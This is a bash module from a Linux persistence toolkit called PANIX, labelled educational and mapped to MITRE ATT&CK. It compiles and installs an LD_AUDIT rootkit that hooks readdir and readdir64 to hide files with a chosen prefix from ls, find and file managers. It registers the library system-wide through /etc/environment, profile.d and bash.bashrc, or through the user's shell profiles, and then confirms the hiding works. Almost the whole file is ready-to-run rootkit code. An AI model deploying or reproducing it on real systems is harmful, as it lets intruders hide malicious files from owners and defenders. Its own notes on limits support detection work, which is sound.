setup_ld_audit() {
	local default=0
	local magic="panix_"

	# LD_AUDIT file-hiding rootkit (educational / technique showcase).
	#
	# This module demonstrates the LD_AUDIT technique (rtld-audit(7))
	# for hiding files from directory listings. It is NOT strict
	# persistence — it is a persistence ENABLER that conceals artifacts
	# whose names start with a configurable magic prefix.
	#
	# How it works:
	#   1. Compile a shared library implementing the rtld-audit API
	#      (la_version, la_objopen, la_symbind64).
	#   2. la_symbind64 intercepts readdir/readdir64 symbol bindings
	#      and redirects them to wrapper functions.
	#   3. Wrappers skip directory entries starting with the magic prefix.
	#   4. Register the library via LD_AUDIT in /etc/environment (root)
	#      or shell profiles (non-root).
	#
	# Result: ls, find, tree, file managers etc. silently skip magic-
	# prefixed entries. Direct access by name still works.
	#
	# Limitations (important — this is an educational module):
	#   - LD_AUDIT is stripped from SUID binary environments by the
	#     kernel, so sudo/su/passwd invocations are NOT affected.
	#   - The LD_AUDIT variable is visible in /proc/PID/environ.
	#   - /etc/environment is a regular readable file.
	#   - Only affects processes spawned with the env var — daemons
	#     started by systemd service units are NOT affected.
	#   - x86-64 only (la_symbind64). 32-bit needs la_symbind32.
	#
	# MITRE ATT&CK: T1574.006 (Hijack Execution Flow: Dynamic Linker)
	#              + T1564.001 (Hide Artifacts: Hidden Files and Directories)
	#
	# Ref: man rtld-audit, man ld.so

	usage_ld_audit() {
		echo "Usage: ./panix.sh --ld-audit [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Deploy LD_AUDIT file-hiding rootkit"
		echo "  --magic <prefix>                   Magic prefix to hide (default: panix_)"
		echo "--help|-h                          Show this help message"
		echo ""
		echo "NOTE: This is an educational module showcasing the LD_AUDIT technique."
		echo "      It is NOT strict persistence — it enables persistence by hiding"
		echo "      files from directory listings (ls, find, etc.)."
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--magic )
				shift
				magic="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --ld-audit --default"
				echo ""
				echo "--default (custom prefix):"
				echo "sudo ./panix.sh --ld-audit --default --magic .hidden_"
				echo ""
				echo "Non-root:"
				echo "./panix.sh --ld-audit --default"
				exit 0
				;;
			--help|-h )
				usage_ld_audit
				exit 0
				;;
			* )
				echo "Invalid option for --ld-audit: $1"
				echo "Try './panix.sh --ld-audit --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 0 ]]; then
		echo "Error: --default must be specified."
		echo "Try './panix.sh --ld-audit --help' for more information."
		exit 1
	fi

	if [[ -z "$magic" ]]; then
		echo "Error: --magic prefix cannot be empty."
		exit 1
	fi

	# ================================================================
	# Step 1: Check for a C compiler
	# ================================================================

	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "[-] Error: No C compiler found (gcc, cc)."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	# ================================================================
	# Step 2: Determine installation paths
	# ================================================================

	local so_name="panix_ld_audit.so"
	local so_dir=""
	local env_target=""

	if check_root; then
		# Root: install system-wide
		for candidate in /usr/local/lib /usr/lib /lib; do
			if [[ -d "$candidate" ]]; then
				so_dir="$candidate"
				break
			fi
		done
		if [[ -z "$so_dir" ]]; then
			so_dir="/usr/local/lib"
			mkdir -p "$so_dir"
		fi
		env_target="/etc/environment"
	else
		# Non-root: install in user directory
		so_dir="$HOME/.local/lib"
		mkdir -p "$so_dir"
		env_target=""  # Will use shell profiles
	fi

	local so_path="${so_dir}/${so_name}"
	echo "[*] Shared library path: $so_path"
	echo "[*] Magic prefix: $magic"

	# ================================================================
	# Step 3: Compile the LD_AUDIT shared library
	# ================================================================
	# The library implements the rtld-audit API:
	#   - la_version: required, returns the audit API version
	#   - la_objopen: returns flags to enable symbol binding auditing
	#   - la_symbind64: intercepts readdir/readdir64 and redirects
	#     to wrappers that filter entries with the magic prefix

	local c_source
	c_source=$(mktemp /tmp/.panix_ld_audit_XXXXXX.c)

	cat > "$c_source" << 'CEOF'
// PANIX LD_AUDIT file-hiding rootkit (educational)
// Hides directory entries starting with a magic prefix from readdir/readdir64.
// Uses the rtld-audit API (la_version, la_objopen, la_symbind64).

#define _GNU_SOURCE
#include <link.h>
#include <string.h>
#include <dirent.h>
#include <elf.h>
#include <stdint.h>

#define MAGIC_PREFIX "PANIX_MAGIC_PREFIX"
#define MAGIC_LEN (sizeof(MAGIC_PREFIX) - 1)

// ---- Original function pointers ----
static struct dirent  *(*real_readdir)(DIR *)   = (void *)0;
static struct dirent64 *(*real_readdir64)(DIR *) = (void *)0;

// ---- Wrapper: readdir ----
static struct dirent *wrap_readdir(DIR *dirp) {
    struct dirent *entry;
    while ((entry = real_readdir(dirp)) != (void *)0) {
        if (strncmp(entry->d_name, MAGIC_PREFIX, MAGIC_LEN) != 0)
            return entry;
    }
    return (void *)0;
}

// ---- Wrapper: readdir64 ----
static struct dirent64 *wrap_readdir64(DIR *dirp) {
    struct dirent64 *entry;
    while ((entry = real_readdir64(dirp)) != (void *)0) {
        if (strncmp(entry->d_name, MAGIC_PREFIX, MAGIC_LEN) != 0)
            return entry;
    }
    return (void *)0;
}

// ---- la_version (required) ----
unsigned int la_version(unsigned int version) {
    return version;
}

// ---- la_objopen: enable symbol auditing for all objects ----
unsigned int la_objopen(struct link_map *map, Lmid_t lmid, uintptr_t *cookie) {
    return LA_FLG_BINDTO | LA_FLG_BINDFROM;
}

// ---- la_symbind64: intercept readdir/readdir64 bindings ----
uintptr_t la_symbind64(Elf64_Sym *sym, unsigned int ndx,
                        uintptr_t *refcook, uintptr_t *defcook,
                        unsigned int *flags, const char *symname) {
    if (strcmp(symname, "readdir") == 0) {
        real_readdir = (typeof(real_readdir))sym->st_value;
        return (uintptr_t)wrap_readdir;
    }
    if (strcmp(symname, "readdir64") == 0) {
        real_readdir64 = (typeof(real_readdir64))sym->st_value;
        return (uintptr_t)wrap_readdir64;
    }
    return sym->st_value;
}
CEOF

	# Replace the magic prefix placeholder
	sed -i "s|PANIX_MAGIC_PREFIX|${magic}|" "$c_source"

	echo "[*] Compiling LD_AUDIT shared library..."
	"$compiler" -shared -fPIC -o "$so_path" "$c_source" -ldl 2>/dev/null
	if [[ $? -ne 0 ]]; then
		# Retry without -ldl (some systems have it built into libc)
		"$compiler" -shared -fPIC -o "$so_path" "$c_source" 2>/dev/null
		if [[ $? -ne 0 ]]; then
			echo "[-] Error: Failed to compile LD_AUDIT shared library."
			rm -f "$c_source"
			exit 1
		fi
	fi

	chmod 0644 "$so_path"
	rm -f "$c_source"
	echo "[+] Compiled: $so_path"

	# ================================================================
	# Step 4: Register LD_AUDIT in the environment
	# ================================================================

	local registered=0

	if check_root; then
		# Root: /etc/environment (system-wide, PAM-sourced)
		if [[ -f "$env_target" ]]; then
			# Remove any existing LD_AUDIT line first
			sed -i '/^LD_AUDIT=/d' "$env_target"
		fi

		# Back up
		if [[ -f "$env_target" ]] && ! [[ -f "${env_target}.panix.bak" ]]; then
			cp "$env_target" "${env_target}.panix.bak"
			echo "[+] Backed up $env_target"
		fi

		echo "LD_AUDIT=${so_path}" >> "$env_target"
		echo "[+] Registered LD_AUDIT in $env_target"
		registered=1

		# Also add to /etc/profile.d/ for login shells
		local profiled="/etc/profile.d/panix_ld_audit.sh"
		printf '#!/bin/sh\n# PANIX LD_AUDIT\nexport LD_AUDIT="%s"\n' "$so_path" > "$profiled"
		chmod 0644 "$profiled"
		echo "[+] Created $profiled"

		# Also add to /etc/bash.bashrc for non-login interactive shells
		local marker="# PANIX_LD_AUDIT"
		local bashrc="/etc/bash.bashrc"
		if [[ -f "$bashrc" ]]; then
			sed -i "/${marker}/d" "$bashrc"
			echo "export LD_AUDIT=\"${so_path}\" ${marker}" >> "$bashrc"
			echo "[+] Registered LD_AUDIT in $bashrc"
		fi
	else
		# Non-root: shell profiles
		local profiles=()
		[[ -f "$HOME/.bashrc" ]] && profiles+=("$HOME/.bashrc")
		[[ -f "$HOME/.profile" ]] && profiles+=("$HOME/.profile")
		[[ -f "$HOME/.zshrc" ]] && profiles+=("$HOME/.zshrc")

		# If no existing profiles, fall back to .bashrc
		if [[ ${#profiles[@]} -eq 0 ]]; then
			profiles=("$HOME/.bashrc")
		fi

		local marker="# PANIX_LD_AUDIT"
		local export_line="export LD_AUDIT=\"${so_path}\" ${marker}"

		for profile in "${profiles[@]}"; do
			# Remove existing PANIX LD_AUDIT lines
			if [[ -f "$profile" ]]; then
				sed -i "/${marker}/d" "$profile"
			fi
			echo "$export_line" >> "$profile"
			echo "[+] Registered LD_AUDIT in $profile"
			registered=1
		done
	fi

	if [[ $registered -eq 0 ]]; then
		echo "[-] Error: Could not register LD_AUDIT in any environment file."
		rm -f "$so_path"
		exit 1
	fi

	# ================================================================
	# Step 5: Quick validation
	# ================================================================
	# Create a test file with the magic prefix and verify it's hidden

	local test_dir
	test_dir=$(mktemp -d /tmp/.panix_audit_test_XXXXXX)
	touch "${test_dir}/${magic}testfile"
	touch "${test_dir}/normal_file"

	# Run ls with LD_AUDIT set and check if magic file is hidden
	local ls_output
	ls_output=$(LD_AUDIT="$so_path" ls "$test_dir" 2>/dev/null)

	local validation_ok=1
	if echo "$ls_output" | grep -q "${magic}testfile"; then
		echo "[!] WARNING: Magic-prefixed file still visible in ls output."
		echo "[!] The LD_AUDIT hook may not be working correctly."
		validation_ok=0
	fi

	if ! echo "$ls_output" | grep -q "normal_file"; then
		echo "[!] WARNING: Normal file not visible — something is wrong."
		validation_ok=0
	fi

	# Clean up test dir
	rm -rf "$test_dir"

	if [[ $validation_ok -eq 1 ]]; then
		echo "[+] Validation passed: magic-prefixed files hidden from ls."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] LD_AUDIT file-hiding rootkit deployed!"
	echo ""
	echo "[*] NOTE: This is an EDUCATIONAL module showcasing the LD_AUDIT"
	echo "    technique. It is NOT strict persistence — it enables persistence"
	echo "    by hiding files whose names start with the magic prefix."
	echo ""
	echo "[*] Shared library: $so_path"
	echo "[*] Magic prefix:   $magic"
	if check_root; then
		echo "[*] Environment:    $env_target + /etc/profile.d/ + /etc/bash.bashrc"
	else
		echo "[*] Profiles:       ${profiles[*]}"
	fi
	echo ""
	echo "[*] Files hidden from: ls, find, tree, file managers, etc."
	echo "[*] Files NOT hidden from:"
	echo "    - SUID binaries (sudo find, etc.) — kernel strips LD_AUDIT"
	echo "    - Direct access by name (cat ${magic}file still works)"
	echo "    - Systemd service processes (no user environment)"
	echo "    - /proc/PID/environ (LD_AUDIT variable is visible)"
	echo ""
	echo "[*] Test: touch /tmp/${magic}secret && ls /tmp/ | grep ${magic}"
	echo "    (should return nothing in a new shell)"
	echo "[*] Verify: LD_AUDIT=\"$so_path\" ls /tmp/ | grep ${magic}"
	echo "    (should also return nothing)"
	echo ""
	echo "[*] The .so itself is named with the magic prefix and hides itself"
	echo "    from directory listings."
}
